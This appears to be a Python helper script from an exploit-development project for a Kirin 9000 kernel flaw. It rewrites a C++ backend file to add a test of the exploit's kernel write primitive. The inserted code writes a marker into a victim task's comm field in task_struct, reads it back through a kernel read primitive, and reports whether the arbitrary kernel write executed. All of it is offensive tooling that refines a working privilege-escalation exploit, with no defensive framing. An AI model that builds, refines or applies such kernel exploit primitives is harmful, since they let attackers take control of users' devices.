#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Rework GLK_TASK_WTEST into the cheap, three-way form:

    store 0x4142434445464748 at child_task->comm     (1 write)
    plant  child_task->comm as the kread target      (1 write)
    fetch  and classify:
        0x45464748 -> STORE EXECUTED
        0x736f6867 -> STORE DID NOT EXECUTE      (comm still "ghos")
        anything else (e.g. 4096) -> READ INVALID (the plant missed)

Two writes per sample, and the classification is unambiguous -- this is the
measurement the write primitive has been missing all along.
"""
import io

P = r'E:\Kirin9000-43499\ghostlock-app\src\core\session\backend\cve_2026_43499_backend.cpp'
s = io.open(P, encoding='utf-8').read()

start = s.index("            /* Does a store into the victim's task_struct execute at all? */")
end = s.index('            /* Identify perf\'s leak')
NEW = '''            /* Does a store into the victim's task_struct execute at all?
             * Two writes, three-way answer. */
            if (std::getenv("GLK_TASK_WTEST") != nullptr) {
                const uintptr_t co = ghostlock::profile::task_comm_off();
                const bool wok = l5_write(child_task + co,
                                          static_cast<uintptr_t>(0x4142434445464748ULL),
                                          "L5 wtest: comm store");
                const bool pok = kread_plant(child_task + co);
                const uint32_t val = pok ? kread_fetch() : 0;
                const char *verdict = (val == 0x45464748U)   ? "STORE EXECUTED"
                                      : (val == 0x736f6867U) ? "STORE DID NOT EXECUTE"
                                                             : "READ INVALID";
                pr_success("L5 wtest: write_ok=%d plant_ok=%d comm=%08x => %s\\n",
                           static_cast<int>(wok), static_cast<int>(pok), val, verdict);
            }

'''
s = s[:start] + NEW + s[end:]
io.open(P, 'w', encoding='utf-8', newline='\n').write(s)
print('WTEST -> three-way form')
